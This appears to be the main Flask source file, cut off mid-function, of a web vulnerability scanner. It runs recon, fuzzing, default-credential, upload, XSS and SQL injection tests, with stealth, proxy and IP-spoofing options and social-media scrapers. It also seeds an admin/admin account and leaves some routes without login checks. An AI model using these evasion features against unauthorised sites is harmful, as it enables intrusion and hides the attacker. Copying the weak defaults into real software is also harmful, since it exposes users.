from flask import Flask, render_template, request, redirect, session, send_file, Response, url_for, jsonify, g
import requests
import socket
import sqlite3
import base64
import ssl
import dns.resolver
from urllib.parse import urlparse
import time
from datetime import datetime
import concurrent.futures
import threading
import json
import subprocess
import platform
import os
import re
import contextlib
import whois # type: ignore
import builtwith # type: ignore
import ipaddress
from dotenv import load_dotenv
from werkzeug.security import generate_password_hash, check_password_hash

# NEW: AI Explanations — using new google-genai SDK
from google import genai as genai_new  # type: ignore
from google.genai import types as genai_types  # type: ignore
try:
    import google.generativeai as genai  # fallback
except Exception:
    genai = None

# Load Environment Variables securely
load_dotenv()

# NEW: Bug Bounty Stealth Engine
try:
    from modules.stealth_engine import patch_requests, stealth_mode_enforcer
    patch_requests()
except ImportError as e:
    print(f"Warning: stealth_engine module not found or failed to load. Stealth mode disabled. ({e})")
    def stealth_mode_enforcer(f): return f

# Suppress insecure request warnings for our scans
import urllib3 # type: ignore
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Check for PySocks (required for SOCKS5/VPN support)
try:
    import socks
    HAS_SOCKS = True
except ImportError:
    HAS_SOCKS = False
    print("WARNING: PySocks not installed. SOCKS5 proxy support will be disabled.")

# Import new fast modules
from modules.recon import (
    check_ip, check_http_info, check_ssl, check_dns, 
    check_ports, enumerate_subdomains, detect_cms
)
from modules.crawler import crawl_and_discover
from modules.fuzzer import fast_dir_fuzz
from modules.auth_tester import test_default_credentials
from modules.file_upload import test_file_upload
from modules.cve_lookup import check_cves_for_technologies
from modules.admin_finder import fast_admin_find
from modules.vulnerability_scanner import scan_vulnerabilities
from modules.xss_scanner import check_xss_single, XSS_PAYLOADS
from modules.osint_scraper import get_instagram_data, get_whatsapp_data, get_facebook_data
from modules.av_engine import scan_file_bytes

app = Flask(__name__)
# Secure Session Key via OS Entropy
app.secret_key = os.getenv("FLASK_SECRET_KEY", os.urandom(32).hex())

# ==========================================
# 🛡️ BASIC APP HARDENING (DEFENSIVE DEFAULTS)
# ==========================================
# NOTE: Keep headers light because many templates use inline styles/scripts.
app.config.update(
    SESSION_COOKIE_HTTPONLY=True,
    SESSION_COOKIE_SAMESITE="Lax",
    SESSION_COOKIE_SECURE=(os.getenv("SESSION_COOKIE_SECURE", "0") == "1"),
)

@app.after_request
def _add_security_headers(resp):
    resp.headers.setdefault("X-Content-Type-Options", "nosniff")
    resp.headers.setdefault("X-Frame-Options", "SAMEORIGIN")
    resp.headers.setdefault("Referrer-Policy", "same-origin")
    return resp


# ==========================================
# 🛑 GEMINI API CONFIGURATION (new google-genai SDK)
# ==========================================
_genai_client = None

def configure_genai():
    global _genai_client
    api_key = os.getenv("GEMINI_API_KEY", "")
    if api_key and not _genai_client:
        try:
            _genai_client = genai_new.Client(api_key=api_key)
            return True
        except Exception as e:
            print(f"AI Configuration Error: {e}")
            return False
    return bool(_genai_client)

def get_ai_response(prompt, system_prompt=None):
    configure_genai()
    if not _genai_client:
        return None, "AI not configured. Please add a valid Gemini API Key in your .env file."

    last_error = ""
    models_to_try = [
        "gemini-2.0-flash-lite",
        "gemini-2.0-flash",
        "gemini-2.5-flash-lite",
        "gemini-2.5-flash",
        "gemini-2.5-pro",
    ]

    full_prompt = f"{system_prompt}\n\n{prompt}" if system_prompt else prompt

    for model_name in models_to_try:
        try:
            response = _genai_client.models.generate_content(
                model=model_name,
                contents=full_prompt,
            )
            if response and response.text:
                return response.text, None
        except Exception as e:
            last_error = str(e)
            if "429" in last_error or "quota" in last_error.lower():
                continue
            if "404" in last_error or "not found" in last_error.lower():
                continue
            if "403" in last_error or "401" in last_error or "API_KEY" in last_error.upper():
                return None, "AI Auth Error: Invalid GEMINI_API_KEY."
            continue

    if "429" in str(last_error) or "quota" in str(last_error).lower():
        return None, "AI quota exceeded. Please wait a moment and try again."
    return None, f"AI Error: {last_error}"

configure_genai()

# ==========================================
# ðŸ›‘ DATABASE & ANTI-LOCKING ENGINE ðŸ›‘
# ==========================================
DB_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "database.db")

def get_db_connection():
    # timeout=15 prevents 'database is locked' errors during heavy parallel writes
    conn = sqlite3.connect(DB_PATH, timeout=15.0)
    # Enable WAL mode for high-speed concurrent I/O
    conn.execute("PRAGMA journal_mode=WAL;")
    return conn

def init_db():
    conn = get_db_connection()
    c = conn.cursor()

    c.execute("""CREATE TABLE IF NOT EXISTS scans(id INTEGER PRIMARY KEY AUTOINCREMENT, url TEXT, ip TEXT, https TEXT, risk TEXT, date TEXT)""")
    try: c.execute("ALTER TABLE scans ADD COLUMN full_report TEXT")
    except sqlite3.OperationalError: pass
    try: c.execute("ALTER TABLE scans ADD COLUMN vulnerability_count INTEGER DEFAULT 0")
    except sqlite3.OperationalError: pass

    c.execute("""CREATE TABLE IF NOT EXISTS reviews(id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT, rating TEXT, comment TEXT, date TEXT)""")
    c.execute("""CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT)""")
    
    # Secure Users Table
    c.execute("""CREATE TABLE IF NOT EXISTS users(id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT UNIQUE, password TEXT)""")
    
    # Insert default admin if it doesn't exist
    c.execute("SELECT * FROM users WHERE username='admin'")
    if not c.fetchone():
        hashed_pw = generate_password_hash("admin", method='pbkdf2:sha256')
        c.execute("INSERT INTO users (username, password) VALUES (?, ?)", ("admin", hashed_pw))

    conn.commit()
    conn.close()

init_db()

# ==========================================
# ðŸ›‘ SSRF PROTECTION ENGINE ðŸ›‘
# ==========================================
def is_safe_target(url):
    """Prevents the scanner from attacking its own host or local network.
    Whitelisted pentest/lab domains are always allowed regardless of their IP."""
    # Domains explicitly designated as safe pentest/lab targets
    PENTEST_WHITELIST = {
        "pentest-ground.com",
        "testphp.vulnweb.com",
        "demo.testfire.net",
        "hackthissite.org",
        "dvwa.co.uk",
        "bwapp.example.com",
        "webscantest.com",
    }
    try:
        hostname = urlparse(url).hostname or ""
        # Allow whitelisted pentest labs regardless of IP
        apex = ".".join(hostname.split(".")[-2:]) if "." in hostname else hostname
        if hostname in PENTEST_WHITELIST or apex in PENTEST_WHITELIST:
            return True, hostname
        ip = socket.gethostbyname(hostname)
        parsed_ip = ipaddress.ip_address(ip)
        if parsed_ip.is_private or parsed_ip.is_loopback:
            return False, "Target resolved to a private/local IP address. Scan aborted."
        return True, ip
    except Exception as e:
        return False, f"Could not resolve hostname: {str(e)}"

# ==========================================
# ðŸ›¡ï¸ PROJECT-STARTUP SECURITY POLICY & PROXIES
# ==========================================
def get_setting(key, default=""):
    try:
        if key == "scan_threads" and getattr(g, 'stealth_mode', False): return "2"
    except Exception: pass
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("SELECT value FROM settings WHERE key=?", (key,))
    row = c.fetchone()
    conn.close()
    return row[0] if row else default

def set_setting(key, value):
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("INSERT OR REPLACE INTO settings (key, value) VALUES (?, ?)", (key, value))
    conn.commit()
    conn.close()

set_setting("proxy_enabled", "off")

def load_config():
    conf = {}
    try:
        conn = get_db_connection()
        c = conn.cursor()
        c.execute("SELECT key, value FROM settings")
        for row in c.fetchall(): conf[row[0]] = row[1]
        conn.close()
    except Exception: pass
    return conf

def get_proxies():
    conf = load_config()
    if conf.get('proxy_enabled') == 'on':
        p_url = conf.get('global_proxy', '')
        if p_url: return {'http': p_url, 'https': p_url}
        p_port = conf.get('proxy_port')
        if p_port:
            url = f"socks5://127.0.0.1:{p_port}"
            return {'http': url, 'https': url}
    return None

def verify_proxy_health(proxies):
    if not proxies: return True, ""
    try:
        requests.get("https://api.ipify.org", timeout=5, proxies=proxies)
        return True, ""
    except Exception as e:
        err_msg = str(e)
        if "conn" in err_msg.lower(): err_msg = "Proxy Connection Refused"
        elif "timeout" in err_msg.lower(): err_msg = "Proxy Connection Timeout"
        return False, err_msg

def calculate_security_score(result):
    """
    Calculates an accurate security score from 100 down to 5,
    accounting for system configuration, SSL/TLS, and active vulnerabilities.
    """
    score = 100
    
    # 1. SSL/TLS and HTTPS check
    # Check if HTTPS was enabled or redirect is active
    https_val = result.get("https")
    if https_val == "Enabled" or https_val is True:
        pass
    else:
        score -= 15  # No SSL/TLS by default
        
    # Check for outdated or strong TLS
    tls_version = result.get("tls")
    if tls_version:
        if tls_version in ["TLSv1.2", "TLSv1.3"]:
            # Good security posture
            pass
        elif tls_version in ["TLSv1.0", "TLSv1.1", "SSLv3", "SSLv2"]:
            score -= 15  # Deprecated protocols
            
    # 2. HTTP Headers & Cookies
    if result.get("security") != "Present":
        score -= 10  # Missing security headers
        
    if result.get("cookies_secure") != "Yes":
        score -= 10  # Unsecured session cookies
        
    # 3. Port exposure
    ports = result.get("ports") or []
    if len(ports) > 8:
        score -= 20
    elif len(ports) > 4:
        score -= 10
        
    # 4. Active vulnerabilities
    vulns = result.get("vulnerability_results") or []
    for vuln in vulns:
        sev = str(vuln.get("severity", "LOW")).upper()
        if sev == "CRITICAL":
            score -= 30
        elif sev == "HIGH":
            score -= 25
        elif sev == "MEDIUM":
            score -= 10
        elif sev == "LOW":
            score -= 5

    # 5. Sensitive fuzzed files
    fuzzed = result.get("fuzzed_files") or []
    if len(fuzzed) > 0:
        score -= min(15, len(fuzzed) * 5)  # exposed sensitive paths
        
    # Bound the score
    score = max(5, min(100, score))
    
    # Map score to risk level
    if score < 40:
        risk = "CRITICAL"
    elif score < 60:
        risk = "HIGH"
    elif score < 80:
        risk = "MEDIUM"
    else:
        risk = "LOW"
        
    return score, risk

# LOGIN
@app.route("/login",methods=["GET","POST"])
def login():
    if request.method=="POST":
        username = request.form["username"]
        password = request.form["password"]
        
        conn = get_db_connection()
        c = conn.cursor()
        c.execute("SELECT password FROM users WHERE username=?", (username,))
        row = c.fetchone()
        conn.close()
        
        if row and check_password_hash(row[0], password):
            session["user"] = username
            return redirect("/")
        else:
            return render_template("login.html", error="Invalid credentials")
    return render_template("login.html")

# LOGOUT
@app.route("/logout")
def logout():
    session.pop("user",None)
    return redirect("/login")

# DOWNLOAD ROUTE
@app.route("/download_zip")
def download_zip():
    return send_file("advanced_cyber_security_scanner_v2.zip", as_attachment=True)

# SCAN STREAM (SSE)
@app.route("/api/scan_stream")
@stealth_mode_enforcer
def scan_stream():
    if "user" not in session: return "Unauthorized", 401
    
    url = request.args.get("url")
    url_proxy = request.args.get("proxy", "").strip()
    emergency_mode = request.args.get("emergency") == "true"
    depth = int(request.args.get("depth", 2))
    scan_mode = request.args.get("scan_mode", "light").strip().lower()
    deep_scan = (scan_mode == "deep")
    
    if not url: return "URL required", 400
    if not url.startswith("http"): url = "http://" + url

    # SSRF Check
    is_safe, ssrf_msg = is_safe_target(url)
    if not is_safe:
        return jsonify({"status": "error", "message": ssrf_msg}), 400

    def generate():
        try:
            yield f"data: {json.dumps({'status': 'initializing', 'message': f'Active Scan Engine Initializing for {url}...'})}\n\n"
            
            full_result = {
                "url": url, "ip": "Unknown", "status": "Unknown", "https": False,
                "risk": "low", "security_score": 100, "server": "Unknown", "technology": "Unknown", 
                "security": "Unknown", "waf": "Unknown", "cookies_secure": "Unknown", "ssl_issuer": "Unknown", 
                "ssl_expiry": "Unknown", "response_time": 0, "tls": False, "redirect_https": False,
                "dns_records": [], "ports": [], "subdomains": [], "fuzzed_files": [], "cms_info": "Unknown", 
                "auth_creds": [], "file_upload_data": [], "cve_data": {}, "crawler_data": {"endpoints": []}, "vulnerability_results": []
            }
            hostname = urlparse(url).hostname
            
            proxies = get_proxies()
            if url_proxy:
                p_url = url_proxy if "://" in url_proxy else "http://" + url_proxy
                proxies = {"http": p_url, "https": p_url}

            if proxies:
                yield f"data: {json.dumps({'message': '🛡️ IDENTITY LOCK ACTIVE: Traffic safely isolated via dictionary proxy.', 'status': 'info'})}\n\n"
                if not emergency_mode:
                    yield f"data: {json.dumps({'status': 'progress', 'message': 'Verifying Proxy tunnel health...'})}\n\n"
                    try:
                        requests.get("https://api.ipify.org", timeout=6, proxies=proxies)
                        yield f"data: {json.dumps({'status': 'progress', 'message': '[OK] Proxy Tunnel is ONLINE.'})}\n\n"
                    except Exception as e:
                        yield f"data: {json.dumps({'status': 'proxy_failure', 'message': f'[!] PROXY ERROR: Connection Refused', 'error': str(e)})}\n\n"
                        yield f"data: {json.dumps({'status': 'completed', 'message': 'Scan aborted to prevent identity leak.', 'result': None})}\n\n"
                        return

            recon_results, supplemental_results = {}, {}
            yield f"data: {json.dumps({'status': 'progress', 'message': 'Launching maximum-speed parallel sweep...'})}\n\n"
            
            # Use a large shared executor so ALL tasks — recon, supplemental,
            # crawler, vuln scan, CVE lookup — share the same thread pool
            # without queuing on each other.
            spoofed_ip = get_setting("spoofed_ip", "")
            extra_h = {"X-Forwarded-For": spoofed_ip} if (spoofed_ip and proxies) else None

            with concurrent.futures.ThreadPoolExecutor(max_workers=50) as executor:
                # ── Phase 1: fire ALL recon + crawler immediately ───────────
                all_futures = {
                    executor.submit(check_ip, hostname):                       "IP",
                    executor.submit(check_dns, hostname):                      "DNS",
                    executor.submit(check_http_info, url, proxies):            "HTTP",
                    executor.submit(check_ssl, hostname):                      "SSL",
                    executor.submit(check_ports, hostname):                    "Ports",
                    executor.submit(enumerate_subdomains, hostname, proxies):  "Subdomains",
                    executor.submit(detect_cms, url, proxies):                 "CMS",
                    executor.submit(test_default_credentials, url, proxies):   "Auth",
                    executor.submit(test_file_upload, url, proxies):           "Upload",
                    executor.submit(fast_dir_fuzz, url, proxies):              "Fuzz",
                    executor.submit(crawl_and_discover, url, depth, proxies):  "Crawler",
                }

                f_vuln = None   # will be launched as soon as Crawler completes
                f_cve  = None   # will be launched as soon as HTTP completes

                try:
                    while all_futures or f_vuln or f_cve:
                        # Wait for ANY future (recon OR the two late-stage ones)
                        watch = dict(all_futures)
                        if f_vuln and not f_vuln.done(): watch[f_vuln] = "VulnScan"
                        if f_cve  and not f_cve.done():  watch[f_cve]  = "CVE"

                        done, _ = concurrent.futures.wait(watch, timeout=2.0, return_when=concurrent.futures.FIRST_COMPLETED)
                        if not done:
                            yield ":heartbeat\n\n"
                            continue

                        for future in done:
                            task_name = watch[future]
                            try:
                                res = future.result()

                                if task_name in ("IP","DNS","HTTP","SSL","Ports","Subdomains"):
                                    recon_results[task_name] = res
                                    # As soon as HTTP is done, launch CVE lookup in parallel
                                    if task_name == "HTTP" and f_cve is None:
                                        server_name = (res or {}).get("server", "")
                                        if server_name and server_name != "Unknown":
                                            try:
                                                from modules.cve_lookup import search_cve_by_keyword
                                                f_cve = executor.submit(search_cve_by_keyword, server_name, proxies)
                                            except Exception:
                                                f_cve = None
                                elif task_name in ("CMS","Auth","Upload","Fuzz","Crawler"):
                                    supplemental_results[task_name] = res
                                    # As soon as Crawler is done, immediately start vuln scan
                                    if task_name == "Crawler" and f_vuln is None:
                                        crawler_data = res or {"endpoints": []}
                                        f_vuln = executor.submit(
                                            scan_vulnerabilities, url, crawler_data,
                                            proxies, extra_h, deep_scan
                                        )
                                        yield f"data: {json.dumps({'status': 'progress', 'message': '[INFO] Crawler done — vulnerability scan launched in parallel.'})}\n\n"
                                elif task_name == "VulnScan":
                                    full_result["vulnerability_results"] = res or []
                                    f_vuln = None
                                elif task_name == "CVE":
                                    server_key = recon_results.get("HTTP", {}).get("server", "server")
                                    full_result["cve_data"] = {server_key: res}
                                    f_cve = None

                                if task_name in ("IP","DNS","HTTP","SSL","Ports","Subdomains","CMS","Auth","Upload","Fuzz","Crawler"):
                                    all_futures.pop(future, None)
                                yield f"data: {json.dumps({'status': 'progress', 'message': f'[OK] {task_name} complete.'})}\n\n"
                            except Exception as ex:
                                all_futures.pop(future, None)
                                if future is f_vuln: f_vuln = None
                                if future is f_cve:  f_cve  = None
                                yield f"data: {json.dumps({'status': 'progress', 'message': f'[!] {task_name} error.'})}\n\n"

                except Exception as e:
                    yield f"data: {json.dumps({'status': 'progress', 'message': f'[!] Critical error: {str(e)}'})}\n\n"

            # ── Assemble final result ───────────────────────────────────────
            http_data = recon_results.get("HTTP") or {"status": "Error", "server": "Unknown", "technology": "Unknown", "security": "Unknown", "waf": "Unknown", "cookies_secure": "Unknown", "response_time": 0}
            ssl_data  = recon_results.get("SSL")  or {"tls": False, "issuer": "Unknown", "expiry": "Unknown", "redirect_https": False}

            full_result.update({
                "ip": recon_results.get("IP", "Unknown"), "dns_records": recon_results.get("DNS", []), 
                "ports": recon_results.get("Ports", []), "subdomains": recon_results.get("Subdomains", []),
                "status": http_data.get("status"), "https": ssl_data.get("tls"), "server": http_data.get("server"), 
                "technology": http_data.get("technology"), "security": http_data.get("security"), "waf": http_data.get("waf"),
                "cookies_secure": http_data.get("cookies_secure"), "ssl_issuer": ssl_data.get("issuer"),
                "ssl_expiry": ssl_data.get("expiry"), "response_time": http_data.get("response_time"),
                "tls": ssl_data.get("tls"), "redirect_https": ssl_data.get("redirect_https"),
                "cms_info": supplemental_results.get("CMS", "Unknown"), "auth_creds": supplemental_results.get("Auth", []),
                "file_upload_data": supplemental_results.get("Upload", []), "fuzzed_files": supplemental_results.get("Fuzz", []),
                "crawler_data": supplemental_results.get("Crawler", {"endpoints": []}),
            })

            # ── Score & risk ───────────────────────────────────────────────
            score, risk = calculate_security_score(full_result)
            full_result["security_score"] = score
            full_result["risk"] = risk

            # ── AI analysis + DB save in parallel ─────────────────────────
            def _get_ai():
                try:
                    prompt = f"Analyze: Server={full_result['server']}, Tech={full_result['technology']}, Vulns={len(full_result['vulnerability_results'] or [])}. Give a 3 sentence expert analysis."
                    ai_resp, ai_err = get_ai_response(prompt)
                    return ai_err if ai_err else ai_resp
                except:
                    return "AI analysis timeout."

            def _save_db():
                try:
                    conn = get_db_connection()
                    c = conn.cursor()
                    c.execute("INSERT INTO scans(url,ip,https,risk,date,full_report,vulnerability_count) VALUES(?,?,?,?,?,?,?)",
                             (url, full_result["ip"], "Yes" if full_result["https"] else "No", full_result["risk"],
                              datetime.now().strftime("%Y-%m-%d %H:%M"), json.dumps(full_result),
                              len(full_result["vulnerability_results"])))
                    conn.commit()
                    row_id = c.lastrowid
                    conn.close()
                    return row_id
                except:
                    return None

            with concurrent.futures.ThreadPoolExecutor(max_workers=2) as fin_ex:
                f_ai = fin_ex.submit(_get_ai)
                f_db = fin_ex.submit(_save_db)
                ai_explanation = f_ai.result()
                scan_row_id   = f_db.result()

            if scan_row_id:
                full_result['scan_id'] = scan_row_id

            yield f"data: {json.dumps({'status': 'completed', 'message': 'Scan complete.', 'result': full_result, 'ai_explanation': ai_explanation})}\n\n"
        except Exception as e:
            yield f"data: {json.dumps({'status': 'completed', 'message': 'Scan crashed.', 'result': None})}\n\n"


    return Response(generate(), mimetype='text/event-stream')

# MAIN SCANNER
@app.route("/", methods=["GET", "POST"])
@stealth_mode_enforcer
def home():
    if "user" not in session: return redirect("/login")
    result, ai_explanation = None, None

    scan_id_param = request.args.get("scan_id")
    if scan_id_param:
        conn = get_db_connection()
        c = conn.cursor()
        c.execute("SELECT full_report FROM scans WHERE id=?", (scan_id_param,))
        row = c.fetchone()
        conn.close()
        if row:
            result = json.loads(row[0])
            result['scan_id'] = int(scan_id_param) 
            ai_explanation, _ = get_ai_response(f"Analyze: Tech={result['technology']}, Vulns={len(result['vulnerability_results'])}. 3 sentences.")

    if request.method == "POST":
        url = request.form["url"]
        if not url.startswith("http"): url = "http://" + url
        
        is_safe, ssrf_msg = is_safe_target(url)
        if not is_safe:
            return f"SSRF Protection Alert: {ssrf_msg}", 400

        proxies = get_proxies()
        hostname = urlparse(url).hostname
        max_threads = min(int(get_setting("scan_threads", "30")), 25) 
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=max_threads) as executor:
            f_ip = executor.submit(check_ip, hostname)
            f_http = executor.submit(check_http_info, url, proxies)
            f_ssl = executor.submit(check_ssl, hostname)
            f_dns = executor.submit(check_dns, hostname)
            f_ports = executor.submit(check_ports, hostname)
            f_subdomains = executor.submit(enumerate_subdomains, hostname, proxies)
            f_fuzzer = executor.submit(fast_dir_fuzz, url, proxies)
            f_cms = executor.submit(detect_cms, url, proxies)
            f_auth = executor.submit(test_default_credentials, url, proxies)
            f_upload = executor.submit(test_file_upload, url, proxies)
            
            scan_depth = int(request.form.get("depth", 2))
            f_crawler = executor.submit(crawl_and_discover, url, scan_depth, proxies) 
            crawler_data = f_crawler.result()
            
            scan_mode = request.form.get("scan_mode", "light").strip().lower()
            deep_scan = (scan_mode == "deep")
            spoofed_ip = get_setting("spoofed_ip", "")
            extra_h = {"X-Forwarded-For": spoofed_ip} if (spoofed_ip and proxies) else None
            f_vuln = executor.submit(scan_vulnerabilities, url, crawler_data, proxies, extra_headers=extra_h, deep_scan=deep_scan)

            ip, http_data, ssl_data, dns_records = f_ip.result(), f_http.result(), f_ssl.result(), f_dns.result()
            ports, subdomains, fuzzed_files = f_ports.result(), f_subdomains.result(), f_fuzzer.result()
            cms_info, auth_creds, file_upload_data = f_cms.result(), f_auth.result(), f_upload.result()
            vulnerability_results = f_vuln.result()

        cve_data = check_cves_for_technologies(cms_info, http_data.get("server", ""), http_data.get("technology", ""), ports)
        https_status = "Enabled" if url.startswith("https") else "Not Enabled"

                # Build temp dict to calculate score accurately
        temp_res = {
            "https": https_status,
            "tls": ssl_data.get("tls"),
            "security": http_data.get("security"),
            "cookies_secure": http_data.get("cookies_secure"),
            "ports": ports,
            "vulnerability_results": vulnerability_results,
            "fuzzed_files": fuzzed_files
        }
        security_score, risk = calculate_security_score(temp_res)

        result = {
            "url": url, "ip": ip, "https": https_status, "status": http_data.get("status"),
            "server": http_data.get("server"), "response_time": http_data.get("response_time"),
            "security": http_data.get("security"), "waf": http_data.get("waf"),
            "cookies_secure": http_data.get("cookies_secure"), "redirect_https": http_data.get("redirect_https"),
            "ports": ports, "technology": http_data.get("technology"), "ssl_issuer": ssl_data.get("issuer"), 
            "ssl_expiry": ssl_data.get("expiry"), "tls": ssl_data.get("tls"), "dns_records": dns_records, 
            "security_score": security_score, "risk": risk, "subdomains": subdomains, "fuzzed_files": fuzzed_files,
            "cms_info": cms_info, "auth_creds": auth_creds, "file_upload_data": file_upload_data,
            "cve_data": cve_data, "crawler_data": crawler_data, "vulnerability_results": vulnerability_results
        }

        ai_resp, _ = get_ai_response(f"Analyze this footprint: HTTP={http_data.get('status')}, TLS={ssl_data.get('tls')}, WAF={http_data.get('waf')}, OpenPorts={ports}. 3 sentences.")
        ai_explanation = ai_resp

        conn = get_db_connection()
        c = conn.cursor()
        c.execute("INSERT INTO scans(url,ip,https,risk,date,full_report,vulnerability_count) VALUES(?,?,?,?,?,?,?)",
            (url, ip, https_status, risk, datetime.now().strftime("%Y-%m-%d %H:%M"), json.dumps(result), len(vulnerability_results)))
        conn.commit()
        result['scan_id'] = c.lastrowid
        conn.close()

    conn = get_db_connection()
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM scans")
    total_scans = c.fetchone()[0]
    c.execute("SELECT SUM(vulnerability_count) FROM scans")
    total_vulns = c.fetchone()[0] or 0
    conn.close()
    
    stats = {"total_scans": total_scans, "total_vulns": total_vulns, "cve_count": get_setting("cve_count", "241K"), "status": "Online"}
    return render_template("index.html", result=result, ai_explanation=ai_explanation, now_date=datetime.now().strftime("%Y-%m-%d"), stats=stats)

# HISTORY & DASHBOARD
@app.route("/history")
def history():
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("SELECT id, url, ip, https, risk, date FROM scans ORDER BY id DESC")
    scans=c.fetchall()
    conn.close()
    return render_template("history.html",scans=scans)

@app.route("/monitoring")
def monitoring():
    if "user" not in session: return redirect("/login")
    return render_template("monitoring.html")

@app.route("/api/ping")
def api_ping():
    host = request.args.get("host")
    if not host: return {"status": "error", "message": "Host required"}, 400
    try:
        param = "-n" if platform.system().lower() == "windows" else "-c"
        command = ["ping", param, "1", host]
        start_time = datetime.now()
        process = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        stdout, stderr = process.communicate()
        end_time = datetime.now()
        latency = int((end_time - start_time).total_seconds() * 1000)
        
        if process.returncode == 0:
            try: ip = socket.gethostbyname(host)
            except: ip = "Target IP"
            return {"status": "success", "latency": latency, "ip": ip}
        else:
            return {"status": "offline"}
    except Exception as e:
        return {"status": "error", "message": str(e)}, 500

@app.route("/report/<int:scan_id>")
def report(scan_id):
    if "user" not in session: return redirect("/login")
    conn = get_db_connection()
    c = conn.cursor()
    c.execute("SELECT url, date, full_report FROM scans WHERE id=?", (scan_id,))
    row = c.fetchone()
    conn.close()
    if not row or not row[2]: return "Report data not found for this scan.", 404
    url, date, full_report_json = row
    report_data = json.loads(full_report_json)
    return render_template("report.html", data=report_data, date=date, url=url, scan_id=scan_id)

@app.route("/auto_scan", methods=["GET", "POST"])
@stealth_mode_enforcer
def auto_scan():
    if "user" not in session: return redirect("/login")
    result = None
    scan_id_param = request.args.get("scan_id")
    if scan_id_param:
        try:
            conn = get_db_connection()
            c = conn.cursor()
            c.execute("SELECT full_report FROM scans WHERE id=?", (scan_id_param,))
            row = c.fetchone()
            conn.close()
            if row:
                result = json.loads(row[0])
                result['scan_id'] = int(scan_id_param)
        except Exception as e: pass
    return render_template("auto_scan.html", result=result)

# ── SQL INJECTION SCANNER ─────────────────────────────────────────────────────
from modules.sql_injection_scanner import (
    check_sql_injection_advanced, run_sqlmap_scan,
    SQL_PAYLOADS, SQL_PAYLOADS_FAST,
    run_union_confirmed_scan, detect_union_columns
)
try:
    from modules.sql_payloads_extended import EXTENDED_SQL_PAYLOADS
    SQL_PAYLOADS = EXTENDED_SQL_PAYLOADS   # use full 7k+ list
except Exception:
    pass

@app.route("/sql_inject", methods=["GET", "POST"])
@stealth_mode_enforcer
def sql_inject():
    if "user" not in session:
        return redirect("/login")

    result = None
    if request.method == "POST":
        url        = str(request.form.get("url", "")).strip()
        param      = str(request.form.get("param", "")).strip()
        method     = str(request.form.get("method", "GET")).upper()
        scan_type  = str(request.form.get("scan_type", "Target"))
        post_data  = str(request.form.get("post_data", ""))
        use_sqlmap = bool(request.form.get("use_sqlmap"))
        deep_scan  = bool(request.form.get("deep_scan"))

        if not url.startswith("http"):
            url = "http://" + url

        is_safe, ssrf_msg = is_safe_target(url)
        if not is_safe:
            return f"SSRF Protection: {ssrf_msg}", 400

        proxies = get_proxies()

        # Parse base params from URL or POST body
        from urllib.parse import urlparse, parse_qsl
        parsed   = urlparse(url)
        base_params = dict(parse_qsl(parsed.query))
        if post_data:
            base_params.update(dict(parse_qsl(post_data)))

        # Auto-detect param if not given
        if not param and base_params:
            param = list(base_params.keys())[0]

        if use_sqlmap:
            try:
                sm = run_sqlmap_scan(url, proxies=proxies)
                result = {
                    "url": url, "param": param, "method": method,
                    "is_sqlmap": True, "vulnerable": sm["vulnerable"],
                    "status": "VULNERABLE" if sm["vulnerable"] else "No SQL Vuln Found",
                    "sqlmap_output": sm["raw_output"], "db_type": sm["db_type"],
                    "sqlmap_payloads": sm["payloads"],
                }
            except Exception as e:
                result = {"status": f"SQLmap Error: {str(e)}", "url": url, "details": "Check if sqlmap is installed in PATH."}
        else:
            from concurrent.futures import ThreadPoolExecutor, as_completed
            payload_list = SQL_PAYLOADS if deep_scan else SQL_PAYLOADS_FAST
            findings = []
            tested   = 0

            # If no param, try to inject into each discovered param
            params_to_test = [param] if param else list(base_params.keys()) or ["id"]
            
            # Use parallel execution for Deep Scan to prevent timeouts
            max_workers = 200 if deep_scan else 60
            timeout_limit = 120 if deep_scan else 45
            
            with ThreadPoolExecutor(max_workers=max_workers) as executor:
                future_to_payload = {}
                for p in params_to_test:
                    for pl in payload_list:
                        fut = executor.submit(
                            check_sql_injection_advanced,
                            url, p, pl, method=method,
                            base_params=base_params, proxies=proxies
                        )
                        future_to_payload[fut] = (p, pl)

                try:
                    for future in as_completed(future_to_payload, timeout=timeout_limit):
                        tested += 1
                        try:
                            res = future.result()
                            if res:
                                findings.append(res)
                                if not deep_scan and len(findings) > 2: # Fast mode: stop early if confirmed
                                    break
                        except Exception:
                            pass
                except Exception:
                    # Timeout or other pool error
                    pass

            # Calculate security score and risk for the gauge
            security_score = 100
            if findings:
                critical_count = len([f for f in findings if f.get("severity") == "CRITICAL"])
                high_count = len([f for f in findings if f.get("severity") == "HIGH"])
                security_score = max(5, 100 - (critical_count * 40) - (high_count * 20))
            
            risk = "LOW"
            if security_score < 50: risk = "HIGH"
            elif security_score < 85: risk = "MEDIUM"

            result = {
                "url": url, "param": param, "method": method,
                "is_sqlmap": False,
                "vulnerable": len(findings) > 0,
                "status": "VULNERABLE" if findings else "No SQL Vuln Found",
                "sqli_results": findings,
                "tested_payloads": tested,
                "scan_mode": "Deep Scan" if deep_scan else "Standard Scan",
                "security_score": security_score,
                "risk": risk,
                "details": f"Scan completed across {len(params_to_test)} parameter(s)."
            }

    return render_template("sql_inject.html", result=result)


# ── SQL API ENDPOINTS (used by HackBar / JS) ──────────────────────────────────
import time as _time

# ── Auto Scan SSE Stream — same deep-scan engine as homepage ─────────────────
@app.route("/api/sql/auto_scan", methods=["GET"])
def api_sql_auto_scan():
    if "user" not in session:
        return jsonify({"error": "Not authenticated"}), 401

    url       = request.args.get("url", "").strip()
    param     = request.args.get("param", "").strip()
    method    = request.args.get("method", "GET").upper()
    post_body = request.args.get("post_body", "").strip()
    mode      = request.args.get("mode", "normal").strip().lower()

    if not url:
        return jsonify({"error": "URL required"}), 400
    if not url.startswith("http"):
        url = "http://" + url

    is_safe, ssrf_msg = is_safe_target(url)
    if not is_safe:
        return jsonify({"error": ssrf_msg}), 400

    def generate():
        proxies = get_proxies()
        from urllib.parse import parse_qsl
        from concurrent.futures import ThreadPoolExecutor, as_completed

        # ── Parse base params ────────────────────────────────────────────────
